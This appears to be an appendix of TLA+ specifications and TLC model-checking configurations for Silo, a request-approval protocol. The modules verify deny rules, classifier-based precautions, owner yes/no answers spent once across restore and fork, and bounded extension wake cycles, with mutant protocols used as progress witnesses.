  /\ slot' = [s \in Copies |-> IF slot[s].st \in {"cls", "parked"} THEN Ended ELSE slot[s]]
  /\ hTok' = {} /\ toH' = {}
  /\ UNCHANGED <<sent, hv, hSpent, cVars, clsQ, aVars, toE>>

-----------------------------------------------------------------------------
(* The classifier, with the recorder: any opinion, about a query it holds.  *)

ClsOpinion(q, o) ==
  /\ q \in clsQ
  /\ clsQ' = clsQ \ {q}
  /\ toH' = toH \cup {PreMsg(q.s, o, q.pe)}
  /\ UNCHANGED <<slot, sent, hVars, cVars, aVars, toE, faults>>

-----------------------------------------------------------------------------
(* The engine.                                                              *)

ERecvAsk ==
  /\ AskMsg \in toE
  /\ toE' = toE \ {AskMsg}
  /\ IF \E k \in Asks : ans[k] = "open"
     THEN UNCHANGED ans
     ELSE IF \E k \in Asks : ans[k] = "none"
          THEN LET k == CHOOSE k \in Asks : ans[k] = "none" /\ \A j \in Asks : j < k => ans[j] # "none"
               IN ans' = [ans EXCEPT ![k] = "open"]
          ELSE UNCHANGED ans
  /\ UNCHANGED <<slot, sent, hVars, cVars, clsQ, ansV, ansDone, toH, faults>>

ERecvDone(k) ==
  /\ DoneMsg(k) \in toE
  /\ toE' = toE \ {DoneMsg(k)}
  /\ ansDone' = [ansDone EXCEPT ![k] = TRUE]
  /\ UNCHANGED <<slot, sent, hVars, cVars, clsQ, ans, ansV, toH, faults>>

EResendRules ==
  /\ RulesMsg(cv) \notin toH
  /\ toH' = toH \cup {RulesMsg(cv)}
  /\ UNCHANGED <<slot, sent, hVars, cVars, clsQ, aVars, toE, faults>>

EResendAns(k) ==
  /\ ans[k] \in {"yes", "no"} /\ ~ansDone[k] /\ AnsMsg(k, ans[k], ansV[k]) \notin toH
  /\ toH' = toH \cup {AnsMsg(k, ans[k], ansV[k])}
  /\ UNCHANGED <<slot, sent, hVars, cVars, clsQ, aVars, toE, faults>>

ECrash ==
  /\ faults < MaxFaults
  /\ faults' = faults + 1
  /\ toH' = {} /\ toE' = {} /\ clsQ' = {}
  /\ UNCHANGED <<slot, sent, hVars, cVars, aVars>>

-----------------------------------------------------------------------------
(* You.                                                                     *)

OwnerAnswer(k, a) ==
  /\ ans[k] = "open"
  /\ ans' = [ans EXCEPT ![k] = a] /\ ansV' = [ansV EXCEPT ![k] = cv]
  /\ toH' = toH \cup {AnsMsg(k, a, cv)}
  /\ UNCHANGED <<slot, sent, hVars, cVars, clsQ, ansDone, toE, faults>>

NewPolicy(p) ==
  /\ cv < MaxV
  /\ cv' = cv + 1
  /\ pol' = [pol EXCEPT ![cv + 1] = p]
  /\ toH' = toH \cup {RulesMsg(cv + 1)}

AddRule(a) ==
  /\ a \notin pol[cv].r /\ NewPolicy([pol[cv] EXCEPT !.r = @ \cup {a}])
  /\ UNCHANGED <<slot, sent, hVars, nextPe, clsQ, aVars, toE, faults>>
RemoveRule(a) ==
  /\ a \in pol[cv].r /\ NewPolicy([pol[cv] EXCEPT !.r = @ \ {a}])
  /\ UNCHANGED <<slot, sent, hVars, nextPe, clsQ, aVars, toE, faults>>

\* Remove the precaution, or set one again: a precaution set again is a new instance.
TogglePrecaution ==
  /\ NewPolicy([pol[cv] EXCEPT !.pe = IF @ # 0 THEN 0 ELSE nextPe])
  /\ nextPe' = IF pol[cv].pe # 0 THEN nextPe ELSE nextPe + 1
  /\ UNCHANGED <<slot, sent, hVars, clsQ, aVars, toE, faults>>

Quiesce ==
  /\ \A s \in Copies : slot[s].st \notin {"cls", "parked"}
  /\ toH = {} /\ toE = {} /\ clsQ = {}
  /\ UNCHANGED vars

-----------------------------------------------------------------------------

Next ==
  \/ GuestSend
  \/ \E m \in HMsgs : HRecvRules(m)
  \/ \E m \in HMsgs : HRecvPre(m)
  \/ \E m \in HMsgs : HRecvAns(m)
  \/ \E s \in Copies : WaitLimit(s)
  \/ \E s \in Copies : HoldLimit(s)
  \/ HCrash
  \/ \E q \in [s : Copies, pe : PEs], o \in Opinions : ClsOpinion(q, o)
  \/ ERecvAsk
  \/ \E k \in Asks : ERecvDone(k)
  \/ EResendRules
  \/ \E k \in Asks : EResendAns(k)
  \/ ECrash
  \/ \E k \in Asks, a \in {"yes", "no"} : OwnerAnswer(k, a)
  \/ \E a \in Acts : AddRule(a)
  \/ \E a \in Acts : RemoveRule(a)
  \/ TogglePrecaution
  \/ Quiesce

Fairness ==
  /\ \A s \in Copies : WF_vars(WaitLimit(s)) /\ WF_vars(HoldLimit(s))
  /\ WF_vars(\E m \in HMsgs : HRecvRules(m))
  /\ WF_vars(\E m \in HMsgs : HRecvPre(m))
  /\ \A k \in Asks : WF_vars(\E m \in HMsgs : m.t = "ans" /\ m.k = k /\ HRecvAns(m))
  /\ \A k \in Asks : WF_vars(ERecvDone(k)) /\ WF_vars(EResendAns(k))
  /\ WF_vars(EResendRules)

Spec == Init /\ [][Next]_vars /\ Fairness

-----------------------------------------------------------------------------
(* Safety: Wave 4E's properties at the seam.                               *)

Fwd(s) == slot[s].st = "fwd"

DenyAlwaysWins          == \A s \in Copies : Fwd(s) => "deny" \notin pol[slot[s].hd].r
PrecautionGrantsNothing == \A s \in Copies : Fwd(s) => (slot[s].how = "yes" \/ Decide(pol[slot[s].hd].r) = "allow")
NoFailOpen              == \A s \in Copies : (Fwd(s) /\ slot[s].pre \in {"hold", "deny", "none"}) => slot[s].how = "yes"
YesSpentOnce            == \A k \in Asks : Cardinality({s \in Copies : Fwd(s) /\ slot[s].how = "yes" /\ slot[s].k = k}) <= 1
YesSeesItsRules         == \A s \in Copies : (Fwd(s) /\ slot[s].how = "yes") => slot[s].hd >= slot[s].va

(* Safety: new at the seam.                                                *)

\* A copy forwarded by the rules while a precaution is in force passed that precaution's opinion.
OpinionFromPrecautionInForce ==
  \A s \in Copies : (Fwd(s) /\ slot[s].how = "rule" /\ pol[slot[s].hd].pe # 0) => slot[s].ope = pol[slot[s].hd].pe

\* A late yes forwards only the next copy of its request ("hold-sentence": "the next copy").
LateYesNextCopyOnly == \A s \in Copies : (Fwd(s) /\ slot[s].via = "tok") => s = slot[s].tn + 1

\* A copy sent after your yes is never held to ask you again while that yes was waiting for it.
NeverAskedAgainAfterYes == \A s \in Copies : slot[s].st = "parked" => ~slot[s].ty

\* The record names the opinion that was given; an opinion it did not act on is not called "go".
RecordNamesOpinion == \A s \in Copies : slot[s].pre = "go" => slot[s].og = "go"

(* Liveness.                                                                *)

EveryWaitEnds  == \A s \in Copies : (slot[s].st \in {"cls", "parked"}) ~> (slot[s].st \in Final)
RulesConverge  == <>[](hv = cv)

(* Positive-progress witnesses: each must be violated (TLC prints the trace). *)
NoLateYesUnderPrecaution == ~\E s \in Copies : Fwd(s) /\ slot[s].via = "tok" /\ slot[s].wpe # 0
NoGoFromPrecautionInForce == ~\E s \in Copies : Fwd(s) /\ slot[s].pre = "go" /\ slot[s].ope = pol[slot[s].hd].pe
NoYesThroughPark == ~\E s \in Copies : Fwd(s) /\ slot[s].via = "park"
=============================================================================
```

### `SiloHoldForkReplay.tla`

A spent yes across restore and fork (3.3).

```tla
---------------------------- MODULE SiloHoldForkReplay ----------------------------
(***************************************************************************)
(* Where Wave 4E's rule 5 keeps "a yes is spent", against restore and fork. *)
(* main holds a request with body h; you answer its ask yes, once. The      *)
(* helper writes that the yes is spent before it forwards (rule 5) and      *)
(* confirms it when spent (rule 6); the engine sends the yes again until    *)
(* confirmed. A checkpoint of main may be taken at any moment; a restore    *)
(* puts main back to it, and the guest, put back too, sends h again. A fork *)
(* f1 of main, now or from the checkpoint, is a second computer whose guest *)
(* sends h too. What a restore puts back and a fork copies is main's folder: *)
(* its disk and whatever Silo keeps beside it.                              *)
(***************************************************************************)
EXTENDS Naturals, TLC

CONSTANTS
  G,                    \* copies of h each guest sends between two restores
  MaxFaults,            \* helper crashes and lost confirmations
  TokDurable,           \* the helper keeps late yeses durably, as it keeps the spent list
  HelperStoreOutside,   \* the helper's durable store is outside main's folder: a restore never puts it back
  ForkGetsNoAnswers     \* a fork starts with no ask, no late yes and no spent list of its parent

\* ACTIONS: MainSend, MainHoldEnds, OwnerYes, MainRecvYes, ERecvDone, EResendYes, Checkpoint,
\*          Restore, ForkNow, ForkFromCheckpoint, ForkSend, HCrash, LoseDone, Quiesce

VARIABLES
  fwd,        \* ghost: copies forwarded on your one yes, in any computer (capped at 2)
  mSent, mParked, mTok, mSpent,  \* main's guest and helper
  fExists, fSent, fTok, fSpent,  \* the fork's guest and helper
  given, yesFly, doneFly, done,  \* the engine: your yes, in flight both ways, confirmed
  cp,         \* main's checkpoint: what a restore puts back, or a fork from it copies
  restored,   \* main was restored once (you restore by hand, not for ever)
  faults

vars == <<fwd, mSent, mParked, mTok, mSpent, fExists, fSent, fTok, fSpent, given, yesFly, doneFly, done, cp, restored, faults>>

NoCp == [taken |-> FALSE, sent |-> 0, tok |-> FALSE, spent |-> FALSE]

TypeOK ==
  /\ fwd \in 0..2 /\ mSent \in 0..G /\ fSent \in 0..G
  /\ {mParked, mTok, mSpent, fExists, fTok, fSpent, given, yesFly, doneFly, done} \subseteq BOOLEAN
  /\ cp \in [taken : BOOLEAN, sent : 0..G, tok : BOOLEAN, spent : BOOLEAN]
  /\ restored \in BOOLEAN /\ faults \in 0..MaxFaults

Init ==
  /\ fwd = 0 /\ mSent = 0 /\ mParked = FALSE /\ mTok = FALSE /\ mSpent = FALSE
  /\ fExists = FALSE /\ fSent = 0 /\ fTok = FALSE /\ fSpent = FALSE
  /\ given = FALSE /\ yesFly = FALSE /\ doneFly = FALSE /\ done = FALSE
  /\ cp = NoCp /\ restored = FALSE /\ faults = 0

Inc(n) == IF n < 2 THEN n + 1 ELSE 2

-----------------------------------------------------------------------------
(* main.                                                                    *)

\* A copy of h reaches main's helper. A late yes forwards it, once; otherwise it is held.
MainSend ==
  /\ mSent < G /\ ~mParked
  /\ mSent' = mSent + 1
  /\ IF mTok /\ ~mSpent
     THEN /\ fwd' = Inc(fwd) /\ mTok' = FALSE /\ mSpent' = TRUE /\ doneFly' = TRUE
          /\ UNCHANGED mParked
     ELSE /\ mParked' = TRUE
          /\ UNCHANGED <<fwd, mTok, mSpent, doneFly>>
  /\ UNCHANGED <<fExists, fSent, fTok, fSpent, given, yesFly, done, cp, restored, faults>>

MainHoldEnds ==
  /\ mParked /\ mParked' = FALSE
  /\ UNCHANGED <<fwd, mSent, mTok, mSpent, fExists, fSent, fTok, fSpent, given, yesFly, doneFly, done, cp, restored, faults>>

OwnerYes ==
  /\ ~given /\ (mParked \/ mSent > 0)
  /\ given' = TRUE /\ yesFly' = TRUE
  /\ UNCHANGED <<fwd, mSent, mParked, mTok, mSpent, fExists, fSent, fTok, fSpent, doneFly, done, cp, restored, faults>>

\* Rule 5 and rule 6 of Wave 4E: spent is written before the forward, confirmed when spent.
MainRecvYes ==
  /\ yesFly /\ yesFly' = FALSE
  /\ CASE mSpent -> /\ doneFly' = TRUE /\ UNCHANGED <<fwd, mParked, mTok, mSpent>>
       [] mTok   -> UNCHANGED <<fwd, mParked, mTok, mSpent, doneFly>>
       [] mParked -> /\ fwd' = Inc(fwd) /\ mParked' = FALSE /\ mSpent' = TRUE /\ doneFly' = TRUE
                     /\ UNCHANGED mTok
       [] OTHER  -> /\ mTok' = TRUE /\ UNCHANGED <<fwd, mParked, mSpent, doneFly>>
  /\ UNCHANGED <<mSent, fExists, fSent, fTok, fSpent, given, done, cp, restored, faults>>

ERecvDone ==
  /\ doneFly /\ doneFly' = FALSE /\ done' = TRUE
  /\ UNCHANGED <<fwd, mSent, mParked, mTok, mSpent, fExists, fSent, fTok, fSpent, given, yesFly, cp, restored, faults>>

EResendYes ==
  /\ given /\ ~done /\ ~yesFly /\ yesFly' = TRUE
  /\ UNCHANGED <<fwd, mSent, mParked, mTok, mSpent, fExists, fSent, fTok, fSpent, given, doneFly, done, cp, restored, faults>>

-----------------------------------------------------------------------------
(* Going back.                                                              *)

\* What main's folder holds of the helper: the spent list when the helper's store is in it,
\* and late yeses too when they are kept durably.
FolderTok   == TokDurable /\ ~HelperStoreOutside
FolderSpent == ~HelperStoreOutside

Checkpoint ==
  /\ ~cp.taken
  /\ cp' = [taken |-> TRUE, sent |-> mSent, tok |-> mTok, spent |-> mSpent]
  /\ UNCHANGED <<fwd, mSent, mParked, mTok, mSpent, fExists, fSent, fTok, fSpent, given, yesFly, doneFly, done, restored, faults>>

\* main goes back to the checkpoint and starts again: its guest is put back, its connections
\* close, and the helper's state comes back from the folder where the folder holds it.
Restore ==
  /\ cp.taken /\ ~restored /\ restored' = TRUE
  /\ mSent' = cp.sent /\ mParked' = FALSE
  /\ mTok' = IF FolderTok THEN cp.tok ELSE IF TokDurable THEN mTok ELSE FALSE
  /\ mSpent' = IF FolderSpent THEN cp.spent ELSE mSpent
  /\ doneFly' = FALSE /\ yesFly' = FALSE
  /\ UNCHANGED <<fwd, fExists, fSent, fTok, fSpent, given, done, cp, faults>>

\* A fork's helper starts from main's helper state, or from nothing of it.
Fork(tok, spent) ==
  /\ ~fExists /\ fExists' = TRUE
  /\ fTok' = IF ForkGetsNoAnswers THEN FALSE ELSE tok
  /\ fSpent' = IF ForkGetsNoAnswers THEN FALSE ELSE spent
  /\ UNCHANGED <<fwd, mSent, mParked, mTok, mSpent, fSent, given, yesFly, doneFly, done, cp, restored, faults>>

ForkNow == Fork(TokDurable /\ mTok, mSpent)
ForkFromCheckpoint == cp.taken /\ Fork(TokDurable /\ cp.tok, cp.spent)

\* The fork's guest, a copy of main's, sends h. Its own hold and ask are not modelled further.
ForkSend ==
  /\ fExists /\ fSent < G
  /\ fSent' = fSent + 1
  /\ IF fTok /\ ~fSpent
     THEN fwd' = Inc(fwd) /\ fTok' = FALSE /\ fSpent' = TRUE
     ELSE UNCHANGED <<fwd, fTok, fSpent>>
  /\ UNCHANGED <<mSent, mParked, mTok, mSpent, fExists, given, yesFly, doneFly, done, cp, restored, faults>>

-----------------------------------------------------------------------------
(* Faults.                                                                  *)

HCrash ==
  /\ faults < MaxFaults /\ faults' = faults + 1
  /\ mParked' = FALSE /\ mTok' = (TokDurable /\ mTok) /\ yesFly' = FALSE /\ doneFly' = FALSE
  /\ UNCHANGED <<fwd, mSent, mSpent, fExists, fSent, fTok, fSpent, given, done, cp, restored>>

LoseDone ==
  /\ faults < MaxFaults /\ doneFly
  /\ faults' = faults + 1 /\ doneFly' = FALSE
  /\ UNCHANGED <<fwd, mSent, mParked, mTok, mSpent, fExists, fSent, fTok, fSpent, given, yesFly, done, cp, restored>>

Quiesce ==
  /\ ~mParked /\ ~yesFly /\ ~doneFly /\ (given => done)
  /\ UNCHANGED vars

Next ==
  \/ MainSend \/ MainHoldEnds \/ OwnerYes \/ MainRecvYes \/ ERecvDone \/ EResendYes
  \/ Checkpoint \/ Restore \/ ForkNow \/ ForkFromCheckpoint \/ ForkSend
  \/ HCrash \/ LoseDone \/ Quiesce

Fairness == WF_vars(MainRecvYes) /\ WF_vars(ERecvDone) /\ WF_vars(EResendYes) /\ WF_vars(MainHoldEnds)

Spec == Init /\ [][Next]_vars /\ Fairness

\* One yes forwards one copy, whatever computer sends it and whatever is put back.
OneYesOneForward == fwd <= 1

\* Liveness: a yes that was spent is confirmed to the engine in the end.
SpentIsConfirmed == (given /\ mSpent) ~> done

\* Positive-progress witness: TLC must find a trace where your yes forwards a copy.
NoForward == fwd = 0
=============================================================================
```

### `SiloTwoExtCycle.tla`

Two extensions and what wakes them (3.5).

```tla
---------------------------- MODULE SiloTwoExtCycle ----------------------------
(***************************************************************************)
(* Two extensions, A and B, both watching main and woken by new lines of   *)
(* the record, as `what-wakes-an-extension` allows, and by each other's    *)
(* opinions, as `extensions-in-sequence` would. Each wake runs a command   *)
(* that may give an opinion: the engine records that tool use as a line    *)
(* (`extension-tool-use-is-a-fact`), and, when a precaution you set rests  *)
(* on that extension, the precaution acts on main and the helper records   *)
(* that too, as a line about main. The guest writes lines of its own.      *)
(* WakePolicy is what decides whether a line wakes an extension:           *)
(*   "w4eModel":  Wave 4E's model: a line of X's own tool use never wakes  *)
(*                X (FilterOwn); everything else wakes.                     *)
(*   "w4eWorded": Wave 4E's rule 9 as written: a line any extension caused  *)
(*                by its tool use never wakes an extension; a line the     *)
(*                helper writes about main wakes.                          *)
(*   "causal":    every line carries the depth of the wake that caused it, *)
(*                plus one, through tool uses and through what a precaution *)
(*                does on an opinion; X never wakes on its own tool use,   *)
(*                and no extension wakes on a line of depth D or more.     *)
(***************************************************************************)
EXTENDS Integers, FiniteSets, TLC

CONSTANTS
  GBudget,     \* lines the guest writes
  D,           \* the fixed depth of extensions in sequence
  Cap,         \* wakes one extension may have in a behaviour before the safety property fails
  WakePolicy,  \* "w4eModel" | "w4eWorded" | "causal"
  PrecActs     \* a precaution you set rests on each extension, and acts on each of its opinions

ASSUME WakePolicy \in {"w4eModel", "w4eWorded", "causal"}

\* ACTIONS: GuestLine, Deliver, Opine, EndQuiet, Quiesce

Exts  == {"A", "B"}
Srcs  == {"guest", "prec"} \cup Exts
Depth == 0..(D + 1)
Lines == [src : Srcs, by : Exts \cup {"none"}, d : Depth]

VARIABLES
  pend,     \* [Exts -> lines waiting to wake it]
  running,  \* [Exts -> depth of the line that woke the running command, or -1]
  wakes,    \* [Exts -> wakes so far]
  gSent,
  seqWoke   \* ghost: an extension was woken by a line another extension caused

vars == <<pend, running, wakes, gSent, seqWoke>>

TypeOK ==
  /\ pend \in [Exts -> SUBSET Lines] /\ running \in [Exts -> {-1} \cup Depth]
  /\ wakes \in [Exts -> 0..(Cap + 1)] /\ gSent \in 0..GBudget /\ seqWoke \in BOOLEAN

Init ==
  /\ pend = [x \in Exts |-> {}] /\ running = [x \in Exts |-> -1]
  /\ wakes = [x \in Exts |-> 0] /\ gSent = 0 /\ seqWoke = FALSE

Wakes(x, l) ==
  CASE WakePolicy = "w4eModel"  -> l.src # x
    [] WakePolicy = "w4eWorded" -> l.src \notin Exts
    [] OTHER                    -> l.src # x /\ l.d < D

\* A new set of lines is written; each wakes the extensions it may wake.
Write(ls) == pend' = [x \in Exts |-> pend[x] \cup {l \in ls : Wakes(x, l)}]

Next1(d) == IF d < D + 1 THEN d + 1 ELSE D + 1

GuestLine ==
  /\ gSent < GBudget /\ gSent' = gSent + 1
  /\ Write({[src |-> "guest", by |-> "none", d |-> 0]})
  /\ UNCHANGED <<running, wakes, seqWoke>>

\* A wake starts the extension's command; one command at a time per extension.
Deliver(x, l) ==
  /\ l \in pend[x] /\ running[x] = -1 /\ wakes[x] <= Cap
  /\ running' = [running EXCEPT ![x] = l.d]
  /\ wakes' = [wakes EXCEPT ![x] = @ + 1]
  /\ pend' = [pend EXCEPT ![x] = @ \ {l}]
  /\ seqWoke' = (seqWoke \/ (l.by \in Exts /\ l.by # x))
  /\ UNCHANGED gSent

\* The command gives an opinion: its tool use is a line, and the precaution's action is one too.
Opine(x) ==
  /\ running[x] # -1
  /\ LET d == Next1(running[x])
         use == {[src |-> x, by |-> x, d |-> d]}
         act == IF PrecActs THEN {[src |-> "prec", by |-> x, d |-> d]} ELSE {}
     IN Write(use \cup act)
  /\ running' = [running EXCEPT ![x] = -1]
  /\ UNCHANGED <<wakes, gSent, seqWoke>>

\* The command ends with no opinion.
EndQuiet(x) ==
  /\ running[x] # -1
  /\ running' = [running EXCEPT ![x] = -1]
  /\ UNCHANGED <<pend, wakes, gSent, seqWoke>>

Quiesce ==
  /\ \A x \in Exts : pend[x] = {} /\ running[x] = -1
  /\ UNCHANGED vars

Next ==
  \/ GuestLine
  \/ \E x \in Exts, l \in Lines : Deliver(x, l)
  \/ \E x \in Exts : Opine(x)
  \/ \E x \in Exts : EndQuiet(x)
  \/ Quiesce

Fairness == \A x \in Exts : /\ WF_vars(\E l \in Lines : Deliver(x, l))
                            /\ WF_vars(Opine(x) \/ EndQuiet(x))

Spec == Init /\ [][Next]_vars /\ Fairness

\* Safety: the wakes of each extension are bounded by what the outside wrote.
WakesBounded == \A x \in Exts : wakes[x] <= Cap

\* Liveness: once the guest stops, the extensions go quiet.
WakesSettle == <>[](\A x \in Exts : pend[x] = {} /\ running[x] = -1)

\* Positive-progress witness: one extension is woken by another's opinion, as
\* `extensions-in-sequence` needs. It must be violated (TLC prints the trace).
NoSeqWake == ~seqWoke
=============================================================================
```

### `W1bProgress.tla`

Progress witnesses and the broken protocol for Wave 4E's `SiloPrecautionWait` (3.1).

```tla
---------------------------- MODULE W1bProgress ----------------------------
(***************************************************************************)
(* Positive-progress witnesses for Wave 4E's SiloPrecautionWait, and one   *)
(* mutant protocol that a classifier's "let it go on" never lets through.  *)
(* The mutant is swapped in by the cfg (HRecvPrecaution <- MutHRecvPrec).  *)
(***************************************************************************)
EXTENDS SiloPrecautionWait

\* Mutant: "let it go on" parks the request for you instead of leaving it to the rules.
MutHRecvPrec(m) ==
  /\ m \in toH /\ m.t = "pre"
  /\ toH' = toH \ {m}
  /\ LET s == m.s IN
     IF slot[s].st # "cls"
     THEN UNCHANGED <<slot, toE>>
     ELSE IF ~pol[hv].p
     THEN LeaveToRules(s, "go")
     ELSE CASE m.a = "go"    -> Park(s, "go", hv)
            [] m.a = "hold"  -> Park(s, "hold", hv)
            [] m.a = "deny"  -> Set(s, "denied", "pre", "deny", hv)
            [] m.a = "pause" -> /\ slot' = [y \in Slots |->
                                              IF slot[y].st \in {"cls", "parked"} THEN Ended ELSE slot[y]]
                                /\ UNCHANGED toE
            [] OTHER         -> NoOpinion(s)
  /\ UNCHANGED <<sent, paused, hv, cv, pol, toR, rKnows, clsQ, clsA, askOpen, clsUp, clsRestarted, faults>>

\* Progress fairness: delivery and the limits of a wait are fair, Silo's limit on a hold is not
\* forced, so a hold lasts until the protocol itself moves it.
FairProg ==
  /\ \A s \in Slots : WF_vars(WaitLimit(s)) /\ WF_vars(RLimit(s))
  /\ WF_vars(\E m \in HMsgs : HRecvPrecaution(m))
  /\ WF_vars(\E s \in Slots : RRecvQuery(s))
  /\ WF_vars(\E m \in HMsgs : HRecvRules(m))
  /\ WF_vars(EResendRules)
SpecProg == Init /\ [][Next]_vars /\ FairProg

\* A "go" that reached the helper for a request the rules allow ends in a forward, a denial,
\* an end, a hold by a rule, or a hold for you because no opinion came first.
GoReady(s) == slot[s].st = "cls" /\ PreMsg(s, "go") \in toH /\ pol[hv].p /\ Decide(pol[hv].r) = "allow"
GoSettled(s) ==
  \/ Fwd(s)
  \/ slot[s].st \in {"denied", "ended"}
  \/ (slot[s].st = "parked" /\ (slot[s].pre = "none" \/ Decide(pol[slot[s].hu].r) = "hold"))
GoLeadsToRules == \A s \in Slots : GoReady(s) ~> GoSettled(s)

\* Safety form of the same witness: a request held after a "go" is held by a rule.
GoParksOnlyByRule ==
  \A s \in Slots : (slot[s].st = "parked" /\ slot[s].pre = "go") => Decide(pol[slot[s].hu].r) = "hold"

\* Reachability witness: TLC must find a trace where "go" lets a request through by the rules.
NoGoForward == ~\E s \in Slots : Fwd(s) /\ slot[s].pre = "go" /\ slot[s].how = "rule" /\ pol[slot[s].hd].p
=============================================================================
```

### `W1aProgress.tla`

Progress witnesses and the broken protocol for Wave 4E's `SiloRulesAndHolds` (3.1, 3.4).

```tla
---------------------------- MODULE W1aProgress ----------------------------
(***************************************************************************)
(* Positive-progress witnesses for Wave 4E's SiloRulesAndHolds, and one    *)
(* mutant protocol in which your yes never forwards anything: the helper   *)
(* keeps every yes as a late yes, and no copy ever spends one. The cfg     *)
(* swaps it in (HRecvAns <- MutHRecvAns, GuestSend <- MutGuestSend).       *)
(***************************************************************************)
EXTENDS SiloRulesAndHolds

\* Mutant arrival: a late yes is never looked at.
MutGuestSend(b) ==
  /\ sent < NSlots
  /\ sent' = sent + 1
  /\ LET s == sent + 1
         d == Decide(issued[hv])
     IN CASE d = "hold" ->
               /\ slot' = [slot EXCEPT ![s] = ParkRec(b, hv)]
               /\ toE' = toE \cup {AskMsg(b)}
          [] d = "allow" ->
               /\ slot' = [slot EXCEPT ![s] = FwdRec(b, "rule", 0, 0, hv)]
               /\ UNCHANGED toE
          [] OTHER ->
               /\ slot' = [slot EXCEPT ![s] = DenyRec("rule", hv)]
               /\ UNCHANGED toE
  /\ UNCHANGED <<hTok, hSpent, hv, coreV, askV, toH, faults>>

\* Mutant answer: a yes is kept for a later copy even when a copy waits for it.
MutHRecvAns(m) ==
  /\ m \in toH /\ m.t = "ans"
  /\ toH' = toH \ {m}
  /\ LET fenced == AnswerFence /\ m.va > hv
         spent  == m.k \in hSpent
         held   == \E t \in hTok : t.k = m.k
         M      == {x \in Slots : slot[x].st = "parked" /\ MatchB(m.b, slot[x].b)}
         tok    == [k |-> m.k, b |-> m.b, va |-> m.va]
     IN CASE fenced -> UNCHANGED <<slot, hTok, hSpent, toE>>
          [] spent  -> /\ toE' = toE \cup {DoneMsg(m.k)}
                       /\ UNCHANGED <<slot, hTok, hSpent>>
          [] held   -> UNCHANGED <<slot, hTok, hSpent, toE>>
          [] m.a = "no" ->
               /\ slot' = [x \in Slots |-> IF x \in M THEN DenyRec("you", hv) ELSE slot[x]]
               /\ hSpent' = hSpent \cup {m.k}
               /\ toE' = toE \cup {DoneMsg(m.k)}
               /\ UNCHANGED hTok
          [] OTHER -> /\ hTok' = hTok \cup {tok}
                      /\ UNCHANGED <<slot, hSpent, toE>>
  /\ UNCHANGED <<sent, hv, coreV, askV, faults>>

\* Progress fairness: messages are delivered and sent again, but Silo's limit on a hold is not
\* forced, so a hold lasts until the protocol itself ends it.
FairProg ==
  /\ WF_vars(\E m \in HMsgs : HRecvRules(m))
  /\ \A k \in Asks : WF_vars(\E m \in HMsgs : m.t = "ans" /\ m.k = k /\ HRecvAns(m))
  /\ WF_vars(\E m \in EMsgs : ERecvDone(m))
  /\ WF_vars(EResendRules)
  /\ \A k \in Asks : WF_vars(EResendAns(k))
SpecProg == Init /\ [][Next]_vars /\ FairProg

\* A copy held while your yes for its body is answered and not yet spent ends: it is
\* forwarded, or denied by a deny rule, or it ends some other way. It never just waits.
YesWaiting(s) ==
  /\ slot[s].st = "parked"
  /\ \E k \in Asks : ans[k] = "yes" /\ askB[k] = slot[s].b /\ k \notin hSpent /\ ~UsedK(k)
YesReleasesHeld == \A s \in Slots : YesWaiting(s) ~> (slot[s].st \in Final)

\* Reachability witness: TLC must find a trace where your yes forwards a request.
NoYesForward == ~\E s \in Slots : Fwd(s) /\ slot[s].how = "yes"
=============================================================================
```

### `W2Progress.tla`

Progress witnesses and the broken protocol for Wave 4E's `SiloExtensionContainment` (3.1).

```tla
---------------------------- MODULE W2Progress ----------------------------
(***************************************************************************)
(* Positive-progress witnesses for Wave 4E's SiloExtensionContainment, and *)
(* one mutant protocol in which no tool call ever takes effect: the engine *)
(* admits calls and then refuses each at execution. The cfg swaps it in    *)
(* (Execute <- MutExecute).                                                *)
(***************************************************************************)
EXTENDS SiloExtensionContainment

MutExecute(a) ==
  /\ a \in adm
  /\ adm' = adm \ {a}
  /\ Line("eng")
  /\ UNCHANGED <<instV, running, calls, exec, opinions, forged, selfWakes, xSent, extSent, faults>>

\* A call admitted under the grants in force takes effect, unless what is granted changes first.
ExecProgress ==
  \A t \in AllTools, ep \in 0..MaxEpoch :
    (epoch = ep /\ \E a \in adm : a.t = t /\ a.aep = ep) ~> ((\E e \in exec : e.t = t) \/ epoch # ep)

\* Reachability witness: TLC must find a trace where an extension's tool call takes effect.
NoExec == exec = {}
=============================================================================
```

### `MutAdmit.tla`

Calls refused at admission, for the dead-action gate (3.1).

```tla
---------------------------- MODULE MutAdmit ----------------------------
EXTENDS SiloExtensionContainment
\* Mutant: the engine refuses every tool call at admission.
MutAdmitAll(c) ==
  /\ c \in calls
  /\ calls' = calls \ {c}
  /\ Line("eng")
  /\ UNCHANGED <<instV, running, adm, exec, opinions, forged, selfWakes, xSent, extSent, faults>>
=============================================================================
```

### Configurations

Every configuration run in section 5, in the order of its tables. `M1bFinal.cfg` is Wave 4E's,
printed in its report.

#### `W1bVacuity.cfg`

```
SPECIFICATION Spec
CONSTANTS
  NSlots = 1
  MaxV = 2
  MaxFaults = 1
  ClsMax = 1
  OnNoOpinion = "hold"
  RecheckAfterWait = TRUE
  GoIsNotAllow = TRUE
  HelperTimer = TRUE
  HRecvPrecaution <- MutHRecvPrec
INVARIANTS TypeOK NoFailOpenOnPrecautionFault PrecautionGrantsNothing DenyAlwaysWins NoWaitWithoutPrecaution
PROPERTIES EveryWaitEnds RulesConverge OnlyYouResume
```

#### `W1bProg-real.cfg`

```
SPECIFICATION SpecProg
CONSTANTS
  NSlots = 1
  MaxV = 2
  MaxFaults = 1
  ClsMax = 1
  OnNoOpinion = "hold"
  RecheckAfterWait = TRUE
  GoIsNotAllow = TRUE
  HelperTimer = TRUE

INVARIANTS TypeOK GoParksOnlyByRule
PROPERTIES GoLeadsToRules
```

#### `W1bProg-mut.cfg`

```
SPECIFICATION SpecProg
CONSTANTS
  NSlots = 1
  MaxV = 2
  MaxFaults = 1
  ClsMax = 1
  OnNoOpinion = "hold"
  RecheckAfterWait = TRUE
  GoIsNotAllow = TRUE
  HelperTimer = TRUE
  HRecvPrecaution <- MutHRecvPrec
INVARIANTS TypeOK GoParksOnlyByRule
PROPERTIES GoLeadsToRules
```

#### `W1bProgLive-mut.cfg`

```
SPECIFICATION SpecProg
CONSTANTS
  NSlots = 1
  MaxV = 2
  MaxFaults = 1
  ClsMax = 1
  OnNoOpinion = "hold"
  RecheckAfterWait = TRUE
  GoIsNotAllow = TRUE
  HelperTimer = TRUE
  HRecvPrecaution <- MutHRecvPrec
INVARIANTS TypeOK
PROPERTIES GoLeadsToRules
```

#### `W1bReach-real.cfg`

```
SPECIFICATION Spec
CONSTANTS
  NSlots = 1
  MaxV = 2
  MaxFaults = 1
  ClsMax = 1
  OnNoOpinion = "hold"
